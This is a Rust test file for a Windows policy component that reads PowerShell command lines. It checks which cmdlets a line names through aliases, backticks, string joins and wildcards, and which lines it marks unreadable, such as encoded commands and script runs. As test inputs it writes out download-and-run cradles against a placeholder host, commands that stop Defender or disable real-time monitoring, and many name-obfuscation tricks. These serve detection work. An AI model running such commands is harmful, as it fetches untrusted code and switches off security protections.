//! What a PowerShell line names as commands, and when it cannot be read: a name is found
//! as the host and the language read it, by position and by its alias, qualified by its module,
//! as a pattern, behind a new line, a call operator, a keyword or a bracket; a string is data
//! unless it is run; and a line is unread where its command is encoded, a script's or
//! standard input's, where a script is run by any route, or where a string it builds is run.

use policy::win::cmdline::Line;
use policy::win::psline::{ALIASES, commands, names, read, read_text, unread};

fn line(raw: &str) -> Line {
    Line::parse(raw, true)
}

fn cmds(raw: &str) -> Vec<String> {
    commands(&line(raw))
}

/// The first `n` commands of a line: those of the text the host starts first, before those of any other
/// place a reading of a parameter that may take a value starts one.
fn first(raw: &str, n: usize) -> Vec<String> {
    cmds(raw).into_iter().take(n).collect()
}

fn text(t: &str) -> Vec<String> {
    read_text(t).commands
}

#[test]
fn a_command_is_found_by_position() {
    assert_eq!(first(r#"powershell -Command "Get-Date; New-Service -Name x""#, 2), ["get-date", "new-service"]);
    assert_eq!(first(r#"powershell -c "Get-Process | Stop-Service""#, 2), ["get-process", "stop-service"]);
    assert_eq!(first(r#"powershell -Command Register-ScheduledTask -TaskName x"#, 1), ["register-scheduledtask"]);
    assert_eq!(first(r#"pwsh -c "$s = Invoke-WebRequest http://h/a; & Set-Service x""#, 2), ["invoke-webrequest", "set-service"]);
    assert_eq!(first(r#"powershell -c "(Get-Item x).Name""#, 1), ["get-item"]);
    // The first word that is no parameter starts the command, with the parameters in front of it.
    assert_eq!(first("powershell Stop-Service WinDefend", 1), ["stop-service"]);
    assert_eq!(first("powershell -NoProfile Stop-Service WinDefend", 1), ["stop-service"]);
    assert_eq!(first("powershell -ep bypass Register-ScheduledTask -TaskName x -Action $a", 1), ["register-scheduledtask"]);
    for form in ["-com", "-comm", "/c", "/Command", "\u{2013}c", "\u{2014}command", "-c:", "-CommandWithArgs", "-cwa"] {
        assert!(names(&line(&format!("powershell {form} Stop-Service x")), "stop-service"), "{form}");
    }
    // Not a command: a path, a branch, a name inside a longer word.
    for not in [r"powershell -File C:\src\new-service\build.ps1", r#"powershell -c "git checkout feature/set-service-name""#, r#"powershell -c "Get-ChildItem C:\src\new-service""#, r#"powershell -c "x.new-service""#, r#"powershell -c "echo new-service-name""#]
    {
        assert!(!names(&line(not), "new-service") && !names(&line(not), "set-service"), "{not}");
    }
}

/// A name that stands after a new line, a dot, a keyword, an assignment, a bracket or a
/// module, or is a pattern or a string run: each is read, as the language reads it.
#[test]
fn a_command_stands_where_the_language_puts_one() {
    for (what, t, want) in [
        ("a new line", "Get-Date\nStop-Service x", "stop-service"),
        ("a new line after a carriage return", "Get-Date\r\nStop-Service x", "stop-service"),
        ("a semicolon", "Get-Date;Stop-Service x", "stop-service"),
        ("a pipe", "Get-Date|Stop-Service", "stop-service"),
        ("and and", "Get-Date && Stop-Service x", "stop-service"),
        ("or or", "Get-Date || Stop-Service x", "stop-service"),
        ("the call operator", "& Stop-Service x", "stop-service"),
        ("the dot operator", ". Stop-Service x", "stop-service"),
        ("a bracket", "(Stop-Service x)", "stop-service"),
        ("a block", "& { Stop-Service x }", "stop-service"),
        ("a subexpression", "echo $(Stop-Service x)", "stop-service"),
        ("an array", "echo @(Stop-Service x)", "stop-service"),
        ("return", "return Stop-Service x", "stop-service"),
        ("foreach in", "foreach ($a in Stop-Service x) {}", "stop-service"),
        ("if", "if (1) { Stop-Service x } else { Start-Service y }", "stop-service"),
        ("an assignment", "$a = Stop-Service x", "stop-service"),
        ("try", "try { Stop-Service x } catch { }", "stop-service"),
        ("a module", r"Microsoft.PowerShell.Management\Stop-Service x", "stop-service"),
        ("a module's own name", r"ScheduledTasks\Register-ScheduledTask -TaskName x", "register-scheduledtask"),
        ("a module of Defender", r"Defender\Set-MpPreference -DisableRealtimeMonitoring 1", "set-mppreference"),
        ("a pattern", "& (gcm Stop-Serv*) x", "stop-service"),
        ("a quoted pattern", "& (Get-Command 'Stop-Serv*') x", "stop-service"),
        ("a pattern of the name", "Stop-Serv?ce x", "stop-service"),
        ("a class", "Stop-Servic[e] x", "stop-service"),
        ("an empty subexpression in the name", r#"& "Stop-Ser$()vice" x"#, "stop-service"),
        ("a variable in the name", "& \"Stop-Ser${v}vice\" x", "stop-service"),
        ("an expression in the name", "& \"Stop-Ser$(1)vice\" x", "stop-service"),
        ("a variable that ends the name", "& \"Stop-$v\" x", "stop-service"),
        ("a name made of strings", "& ('Stop-'+'Service') x", "stop-service"),
        ("a name made of strings, in either quote", r#"& ("Stop-" + 'Service') x"#, "stop-service"),
        ("a quote in the middle of a name", r#"Stop-Ser"vice" x"#, "stop-service"),
        ("a quote and a name", r#""Stop-Ser"vice x"#, "stop-service"),
        ("a backtick", "Stop-Ser`vice x", "stop-service"),
        ("a smart quote", "& \u{2018}Stop-Service\u{2019} x", "stop-service"),
        ("a here-string that is a statement", "@'\nStop-Service x\n'@", "stop-service"),
        ("a double-quoted here-string called", "& @\"\nStop-Service x\n\"@", "stop-service"),
        ("a string that is the whole statement", "'Stop-Service x'", "stop-service"),
        ("a name as the value of a variable", "$s = 'Stop-Service'; & $s x", "stop-service"),
        ("an expression of a string", "echo \"$(Stop-Service x)\"", "stop-service"),
        ("a block comment between", "Get-Date <# Stop-Service #>; Start-Service y", "start-service"),
        ("a name after a comment's line", "Get-Date # a note\nStop-Service x", "stop-service"),
        ("a name as the argument of a command, bare", "Write-Host Stop-Service", "stop-service"),
        ("an alias", "spsv x", "stop-service"),
        ("an alias after a pipe", "Get-Date | spsv", "stop-service"),
    ] {
        assert!(text(t).iter().any(|c| c == want), "{what}: {t:?} gave {:?}", text(t));
    }
}

/// A name inside quoted data is not read, which a commit message or a log line needs: only a
/// string that is run is, and a string that is a name and nothing else.
#[test]
fn quoted_data_is_not_read() {
    for t in [
        "Write-Host 'Stop-Service done'",
        "git commit -m 'Set-Service: fix the build'",
        r#"Write-Output "Invoke-WebRequest failed""#,
        "echo 'start the server with -verb runas'",
        r#"git commit -m "Remove-Service is gone""#,
        "$msg = 'Stop-Service failed'",
        "return 'Stop-Service failed'",
        "Write-Host (\"Register-ScheduledTask\" + \" was called\")",
        "# Stop-Service later",
        "<# Stop-Service #> Get-Date",
        "echo @'\nStop-Service x\n'@",
        "Write-Host 'a' 'Stop-Service x'",
    ] {
        let found = text(t);
        assert!(!found.iter().any(|c| matches!(c.as_str(), "stop-service" | "set-service" | "remove-service" | "invoke-webrequest" | "register-scheduledtask")), "{t:?} gave {found:?}");
    }
    assert!(!read_text("echo 'start the server with -verb runas'").commands.contains(&"start-process".to_owned()));
    // The commands that are not data: a string run.
    for t in ["iex 'Stop-Service x'", "Invoke-Expression \"Stop-Service x\"", "& ([scriptblock]::Create('Stop-Service x'))", "Start-Process powershell -ArgumentList '-c Stop-Service x'", "Start-Process powershell -ArgumentList '-c', 'Stop-Service x'", r#"Start-Process "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -ArgumentList '-c Stop-Service x'"#, "saps pwsh.exe -ArgumentList 'Stop-Service x'", "Start-Process -FilePath cmd -ArgumentList '/c sc stop x & powershell Stop-Service x'"] {
        assert!(text(t).iter().any(|c| c == "stop-service"), "{t:?} gave {:?}", text(t));
    }
    // And one that is a name alone, which a variable may carry to a call.
    assert!(text("$s = 'Stop-Service'").iter().any(|c| c == "stop-service"));
    assert!(text("$s = 'ScheduledTasks\\Register-ScheduledTask'").iter().any(|c| c == "register-scheduledtask"));
    assert!(!text("$s = 'Stop-Service '").is_empty() && text("$s = 'Stop-Service '").iter().any(|c| c == "stop-service"), "its white space is not a name");
}

#[test]
fn a_name_is_read_through_backticks_and_joined_strings_and_aliases() {
    assert!(names(&line(r#"powershell -c "Register-Sched`uledTask -TaskName x""#), "register-scheduledtask"));
    assert!(names(&line(r#"powershell -c "& ('Register-'+'ScheduledTask') x""#), "register-scheduledtask"));
    assert!(names(&line(r#"powershell -c "& ('Reg'+'ister-'+'Scheduled'+'Task') x""#), "register-scheduledtask"));
    assert!(names(&line(r#"powershell -c "& (\"Register-\" + \"ScheduledTask\") x""#), "register-scheduledtask"));
    assert!(names(&line(r#"powershell -c "iwr http://h/a""#), "invoke-webrequest"));
    assert!(names(&line(r#"powershell -c "wget http://h/a""#), "invoke-webrequest"));
    assert!(names(&line(r#"powershell -c "saps cmd""#), "start-process"));
    assert!(!names(&line(r#"powershell -c "sc create x""#), "set-content"), "sc is Set-Content and no tool of the table");
    for (alias, cmdlet) in ALIASES {
        assert!(names(&line(&format!("powershell -c \"{alias} x\"")), cmdlet), "{alias}");
        assert!(names(&line(&format!("powershell -c \"echo {alias}\"")), cmdlet), "{alias} as a bare word");
    }
}

#[test]
fn a_line_is_unread_where_its_command_is_not_on_it() {
    for raw in [
        "powershell -EncodedCommand SQBlAFgA",
        "powershell -enc SQBlAFgA",
        "pwsh -e SQBlAFgA",
        "powershell -ConfigurationName x -EncodedCommand SQBlAFgA",
        "pwsh -i -e SQBlAFgA",
        r"powershell -File C:\x\a.ps1",
        "powershell -f a.ps1 -x",
        "powershell -Command -",
        "powershell -",
        r#"powershell -c "iex (iwr http://h/a)""#,
        r#"powershell -c "Invoke-Expression $s""#,
        r"pwsh C:\x\evil.ps1",
        r"powershell .\evil.ps1",
        r"powershell -c C:\x\evil.ps1",
        r#"powershell -c "& C:\x\evil.ps1""#,
        r#"powershell -c ". .\evil.ps1""#,
        r#"powershell -c "Invoke-Command -FilePath C:\x\a.ps1""#,
        r#"powershell -c "icm -f a.ps1""#,
        r#"powershell -c "Import-Module C:\x\a.psm1""#,
        r#"powershell -c "& 'C:\x\evil.ps1'""#,
        "powershell -NoProfile -c \"Get-Content a | iex\"",
        "powershell -NoP iex (New-Object Net.WebClient).DownloadString('http://h/a')",
    ] {
        assert!(unread(&line(raw)), "{raw}");
    }
    for raw in [
        "powershell",
        r#"powershell -Command "Get-Date""#,
        r#"powershell -NoProfile -ExecutionPolicy Bypass -Command "Get-Date""#,
        "powershell Get-Process",
        r#"powershell -c "npm install @types/node""#,
        r#"powershell -c "git add build.ps1""#,
        r"powershell -Command C:\src\new-service\build.cmd",
        r#"powershell -c "Get-Help about_Scripts""#,
        r#"powershell -c "Import-Module posh-git""#,
        r#"powershell -c "echo 'iexplore'""#,
    ] {
        assert!(!unread(&line(raw)), "{raw}");
    }
}

/// Text added after a string cannot hide the name that came before it: joined strings are read
/// as each prefix of the join, so a line is never less than what its beginning names.
#[test]
fn text_added_after_a_name_never_hides_it() {
    let base = r#"powershell -c "& 'Register-ScheduledTask'"#;
    for more in [" + 'x'", " + \"x\"", "'+'x", " x", " ; y"] {
        assert!(names(&line(base), "register-scheduledtask") && names(&line(&format!("{base}{more}")), "register-scheduledtask"), "{more}");
    }
    let joined = "& ('Stop-'+'Service'";
    for more in [" + 'x'", " + 'x' + 'y'", ")", ") x", "'", " + $a"] {
        assert!(text(joined).iter().any(|c| c == "stop-service") && text(&format!("{joined}{more}")).iter().any(|c| c == "stop-service"), "{more}");
    }
}

/// The reading's results are what they say, by value: the parameters that were given to a
/// command are kept as written.
#[test]
fn the_parameters_of_a_command_are_kept() {
    let r = read(&line(r#"powershell -c "Start-Process cmd -Cred $c; Stop-Service -Name x""#));
    assert!(r.has_param("start-process", "credential") && !r.has_param("stop-service", "credential") && r.has_param("stop-service", "name"));
    let r = read(&line("powershell Start-Process cmd -Credential:$c"));
    assert!(r.has_param("start-process", "credential"));
    assert!(!read(&line("powershell Start-Process cmd -Verb x")).has_param("start-process", "credential"));
}

/// Work is linear in a hostile line, and a text over the bound is unread: the longest a line can be,
/// and texts far beyond it, of the shapes that could make a scan quadratic, are read at once.
#[test]
fn a_hostile_line_is_read_in_linear_work() {
    let long = |unit: &str| format!("powershell -c \"{}\"", unit.repeat(32_000 / unit.len().max(1)));
    for unit in ["'+", "'  +  '", " ", "`", "a;", "a|", "(", "\"", "x-", "a ' + ' b ", "$(", "@'\n", "&", ". ", "{", "Stop-Serv*;", "-i ", "x ' ", "<#", "'' "] {
        let l = line(&long(unit));
        let started = std::time::Instant::now();
        let _ = (commands(&l), unread(&l));
        eprintln!("timing line {unit:?} to the longest a line can be: {} ms", started.elapsed().as_millis());
        assert!(started.elapsed().as_secs() < 5, "{unit:?}");
    }
    for unit in ["(", "'", "\"", "-", "`", "$(", "a;", "'a'+", "{", "@'\n"] {
        let t = unit.repeat(2_000_000 / unit.len());
        let started = std::time::Instant::now();
        let r = read_text(&t);
        assert!(r.unread, "{unit:?}: over the bound is unread");
        eprintln!("timing read_text {unit:?} x {}: {} ms", t.len() / unit.len(), started.elapsed().as_millis());
        assert!(started.elapsed().as_secs() < 5, "{unit:?}");
    }
}

/// A command stands where the language puts one, shown with a name that no table knows, so that only
/// its place can find it; and an unknown name is no command as an argument or inside a string.
#[test]
fn a_position_is_a_command_position() {
    for (what, t) in [
        ("a new line", "Get-Date\nGet-Marker x"),
        ("a carriage return", "Get-Date\r\nGet-Marker x"),
        ("a semicolon", "Get-Date;Get-Marker x"),
        ("a pipe", "Get-Date|Get-Marker"),
        ("and and", "Get-Date && Get-Marker x"),
        ("or or", "Get-Date || Get-Marker x"),
        ("the call operator", "& Get-Marker x"),
        ("the dot operator", ". Get-Marker x"),
        ("a bracket", "(Get-Marker x)"),
        ("a block", "& { Get-Marker x }"),
        ("a subexpression", "echo $(Get-Marker x)"),
        ("an array", "echo @(Get-Marker x)"),
        ("return", "return Get-Marker x"),
        ("foreach in", "foreach ($a in Get-Marker x) {}"),
        ("if", "if (1) { Get-Marker x }"),
        ("else", "if (0) { 1 } else { Get-Marker x }"),
        ("an assignment", "$a = Get-Marker x"),
        ("try", "try { Get-Marker x } catch {}"),
        ("while", "while (Get-Marker x) {}"),
        ("a module", r"Some.Module\Get-Marker x"),
        ("a string called", "& 'Get-Marker' x"),
        ("a here-string statement", "@'\nGet-Marker x\n'@"),
        ("a here-string with carriage returns", "@'\r\nGet-Marker x\r\n'@"),
        ("a backtick in the name", "Get-Mar`ker x"),
        ("a comment before", "# a note\nGet-Marker x"),
    ] {
        assert!(text(t).iter().any(|c| c == "get-marker"), "{what}: {t:?} gave {:?}", text(t));
    }
    for t in ["Write-Host Get-Marker", "echo x Get-Marker", "Get-ChildItem Get-Marker", "Write-Host 'Get-Marker'", "echo \"Get-Marker\"", "Write-Host # Get-Marker", "Write-Host <# Get-Marker #> x", "echo @'\nGet-Marker\n'@"] {
        assert!(!text(t).iter().any(|c| c == "get-marker"), "{t:?} gave {:?}", text(t));
    }
    // A script named in a position that runs it is unread, and as an argument that does not run it, it is not.
    for t in ["& .\\a.PS1", ". C:\\x\\a.psm1", "'C:\\x\\a.psd1'", "Import-Module .\\a.psd1", "ipmo a.PSM1", "icm -FilePath a.ps1", "icm -fi a.ps1", "& 'a b.ps1'"] {
        assert!(read_text(t).unread, "{t}");
    }
    for t in ["git add a.ps1", "Get-Content a.ps1", "Copy-Item a.ps1 b", "Import-Module posh-git", "icm -ScriptBlock { 1 }"] {
        assert!(!read_text(t).unread, "{t}");
    }
}

/// A pattern that names too little to be read against the tables is unread, and one that names a
/// few commands names each: the strict reading, for a call through a pattern.
#[test]
fn a_pattern_is_read_against_every_command_it_could_name() {
    for t in ["& *", "& ??", "& (gcm *)", "& s*"] {
        assert!(read_text(t).unread, "{t}");
    }
    let r = read_text("& Stop-Serv*");
    assert!(r.commands.contains(&"stop-service".to_owned()) && !r.unread, "{r:?}");
    let r = read_text("& *-Service");
    for c in ["stop-service", "start-service", "set-service", "new-service", "remove-service", "restart-service"] {
        assert!(r.commands.iter().any(|x| x == c), "{c} in {r:?}");
    }
    assert!(!r.commands.contains(&"stop-scheduledtask".to_owned()));
    // More patterns than can be matched in bounded work are unread.
    assert!(read_text(&"& Stop-Serv*; ".repeat(100)).unread);
}

/// A line that a parameter that may take a value gives more places to start the command at than
/// can be read in bounded work is unread, and a few places are each read.
#[test]
fn a_line_with_too_many_places_for_the_command_is_unread() {
    assert!(unread(&line(&format!("pwsh {}", "-i x ".repeat(40)))));
    assert!(!unread(&line("pwsh -i x -c Get-Date")));
    assert!(!unread(&line("pwsh -s x -v y -c Get-Date")));
}
